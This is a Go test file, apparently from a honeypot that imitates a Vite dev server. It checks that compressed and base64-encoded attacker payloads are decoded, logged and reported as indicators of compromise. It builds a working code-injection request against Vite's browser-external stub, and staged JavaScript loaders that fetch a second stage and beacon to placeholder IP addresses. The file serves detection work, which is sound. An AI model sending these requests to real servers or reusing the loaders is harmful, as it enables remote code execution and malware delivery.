package core

import (
	"bufio"
	"bytes"
	"compress/flate"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"slices"
	"strings"
	"testing"
	"time"
)

// viteBreakout is a request that breaks out of Vite's browser-external stub and runs code in
// evalValue, as the bots do (vite's own tests have the same helper).
func viteBreakout(code string) string {
	var b strings.Builder
	for _, c := range []byte("`);}});\n" + code + ";\nvar z=new Proxy({},{get(_,key){throw new Error(`") {
		if c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || strings.IndexByte("/:;,=._-()!*$+@", c) >= 0 {
			b.WriteByte(c)
		} else {
			fmt.Fprintf(&b, "%%%02X", c)
		}
	}
	return "/@id/__vite-browser-external:" + b.String() + "?import"
}

func rawDeflate(b []byte) []byte {
	var out bytes.Buffer
	w, _ := flate.NewWriter(&out, flate.BestCompression)
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// viteEvents sends each URI to a vite listener of s and answers the telemetry events once n vite
// events are logged.
func viteEvents(t *testing.T, s *Server, log *intelLog, uris ...string) []map[string]any {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	for _, u := range uris {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte("GET " + u + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nConnection: close\r\n\r\n"))
		if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
			t.Fatalf("%.80s: %q %v", u, l, err)
		}
		c.Close()
	}
	var evs []map[string]any
	for end := time.Now().Add(10 * time.Second); ; time.Sleep(50 * time.Millisecond) {
		evs = nil
		n := 0
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) == nil {
				evs = append(evs, ev)
				if ev["event"] == "vite" {
					n++
				}
			}
		}
		if n >= len(uris) || time.Now().After(end) {
			return evs
		}
	}
}

// The text a payload inflates (zlib) is logged as payload_decoded, once, and its addresses reach
// the IOC feed: a text it only inflates under its zlib call, and a stage 2 it runs (G2) as the
// Function body it is, not twice.
func TestViteInflatedIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	only := "require('https').get('http://203.0.113.45:8443/s2.js')"
	inflateOnly := viteBreakout("import.meta.glob('./*',{[Function`return process.getBuiltinModule('zlib').inflateRawSync(Buffer.from('" +
		base64.StdEncoding.EncodeToString(rawDeflate([]byte(only))) + "','base64')).toString()```]:1})")
	s1 := `const B=globalThis.Buffer,m=process.getBuiltinModule?process.getBuiltinModule.bind(process):null;if(m)return Function(m("zlib").inflateRawSync(B.from(arguments[0],"base64url")).toString())();return"none"`
	s2 := `for(;;){}fetch("http://198.51.100.23:8080/beacon")`
	g2 := viteBreakout("import.meta.glob(\"/*\",{[{toString:Function`return Function(globalThis.Buffer.from(\"" + base64.RawURLEncoding.EncodeToString([]byte(s1)) +
		"\",\"base64url\").toString())(\"" + base64.RawURLEncoding.EncodeToString(rawDeflate([]byte(s2))) + "\")`}]:1})")
	evs := viteEvents(t, s, &log, inflateOnly, g2)
	sum := func(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }
	decoded := map[string][]string{} // sha256 -> the apis that logged it
	iocs := map[string][]string{}
	for _, ev := range evs {
		switch ev["event"] {
		case "payload_decoded":
			sums := ev["sha256"].([]any)
			decoded[sums[0].(string)] = append(decoded[sums[0].(string)], ev["api"].(string))
		case "ioc":
			iocs[ev["kind"].(string)] = append(iocs[ev["kind"].(string)], ev["value"].(string))
		}
	}
	if got := decoded[sum(only)]; !slices.Equal(got, []string{"zlib.inflateRawSync"}) {
		t.Errorf("inflated text: logged by %q", got)
	}
	if got := decoded[sum(s2)]; !slices.Equal(got, []string{"Function"}) {
		t.Errorf("stage 2: logged by %q", got)
	}
	for kind, want := range map[string]string{"url": "http://203.0.113.45:8443/", "addr": "198.51.100.23:8080"} {
		if !slices.Contains(iocs[kind], want) {
			t.Errorf("no %s IOC %s: %v", kind, want, iocs)
		}
	}
}
